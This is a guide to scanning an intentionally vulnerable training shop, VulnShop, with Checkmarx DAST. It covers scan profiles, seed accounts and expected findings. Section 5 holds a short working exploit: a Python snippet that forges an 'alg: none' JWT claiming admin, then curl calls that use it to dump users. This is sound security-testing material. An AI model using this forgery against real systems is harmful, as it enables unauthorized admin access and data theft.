# Running a Checkmarx DAST Scan Against VulnShop

This assumes **Checkmarx One (AST) DAST** (formerly Checkmarx DAST /
"AppSec Testing"), CLI or SaaS UI. Adjust names slightly for your tenant/version.

## 1. Get the target running

```bash
docker compose up -d --build
# App now listening on http://localhost:3000
curl http://localhost:3000/api/health
```

If Checkmarx runs as a SaaS scanner, it needs network access to the app.
Options:
- Expose the container publicly on a scoped test host (only ever a throwaway
  test box, never production infra), or
- Run the **Checkmarx DAST on-prem/agent scanner** on the same host/network as
  the container, or
- Use a tunnel (e.g. ngrok) for a quick ad-hoc scan - fine for training, not
  for anything you care about keeping private, since this app has zero auth
  hardening.

## 2. Seed accounts for authenticated scanning

| username | password   | role  |
|----------|-----------|-------|
| admin    | Admin@123 | admin |
| alice    | Password1 | user  |
| bob      | Password1 | user  |

## 3. Scan profile #1 - full storefront (website crawl)

- **Scan type:** DAST (crawl-based)
- **Target URL:** `http://<host>:3000/`
- **Authentication:** Scripted / Form-based
  - Login URL: `POST /api/auth/login`
  - Body: `{"username":"alice","password":"Password1"}`
  - Response: JSON body contains `token` - configure Checkmarx to extract
    `token` and replay it as header `Authorization: Bearer {token}` on every
    subsequent request (Checkmarx DAST supports "Header injection from login
    response" / custom auth scripts for this).
- **Scope:** include `/`, `/login.html`, `/admin.html`, `/api/*`
- **Exclude:** none - the shadow `/api/v1/*` endpoints are unlinked from the
  UI on purpose, so make sure "only crawl discovered links" is OFF, or
  separately add `/api/v1/users` as a seed URL, to prove your DAST config
  finds undocumented/shadow APIs too.

Expected finding categories: SQL Injection, Reflected/Stored XSS, Broken
Access Control, Sensitive Data Exposure, Security Misconfiguration (missing
headers, permissive CORS), Path Traversal, SSRF, Command Injection.

## 4. Scan profile #2 - dedicated API scan (`/api/vapi`)

- **Scan type:** API Scan (OpenAPI-driven)
- **API definition:** import `checkmarx/openapi-vapi.yaml` from this repo
- **Base URL override:** `http://<host>:3000`
- **Authentication:** same Bearer-token flow as above, obtained once via
  `/api/auth/login`, applied to every request in the collection
- **Fuzzing parameters:** enable path-parameter fuzzing on `{id}` /
  `{userId}` (this is what surfaces the BOLA findings) and body-parameter
  fuzzing on `amount`, `q`, `message`

This profile isolates results to the OWASP API Top 10-style issues:
BOLA/IDOR, Broken Function Level Authorization, Excessive Data Exposure,
Mass Assignment, Improper Assets Management (the unauthenticated `/api/v1`
shadow endpoints), and Injection.

## 5. Testing the JWT vulnerabilities specifically

Checkmarx DAST's crawler will catch some of this indirectly (e.g. it may
flag missing JWT expiration or weak algorithm via passive checks / API
security rules if enabled), but the exploit chain is best demonstrated
manually (Postman/Burp/curl) alongside the DAST run, then documented as a
manual finding to correlate with the automated report:

```bash
# 1. Log in normally to get a real token
curl -s -X POST http://localhost:3000/api/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"alice","password":"Password1"}'

# 2. Forge an "alg: none" token claiming admin role (no signature needed)
python3 - <<'EOF'
import base64, json
def b64url(d): return base64.urlsafe_b64encode(d).rstrip(b'=').decode()
h = b64url(json.dumps({"alg":"none","typ":"JWT"}).encode())
p = b64url(json.dumps({"id":1,"username":"admin","role":"admin"}).encode())
print(f"{h}.{p}.")
EOF

# 3. Use the forged token against an admin-only endpoint
curl -s http://localhost:3000/api/admin/users \
  -H "Authorization: Bearer <forged-token-from-step-2>"
```

A successful response (full user dump) confirms VULN-JWT-02. See
`VULNERABILITIES.md` for the full catalog and CWE/OWASP mappings you can
paste into your scan report as expected/confirmed findings.

## 6. Suggested severity triage for the report

Map DAST findings to `VULNERABILITIES.md` IDs so you can validate
true-positive rate: for each finding Checkmarx reports, find the matching
`VULN-*` ID and mark confirmed/not-confirmed. Anything Checkmarx *misses*
from that list is useful signal about DAST coverage gaps (e.g. DAST tools
generally cannot detect JWT `alg:none` or business-logic price tampering
without a custom rule/script, so expect to need manual testing for those).
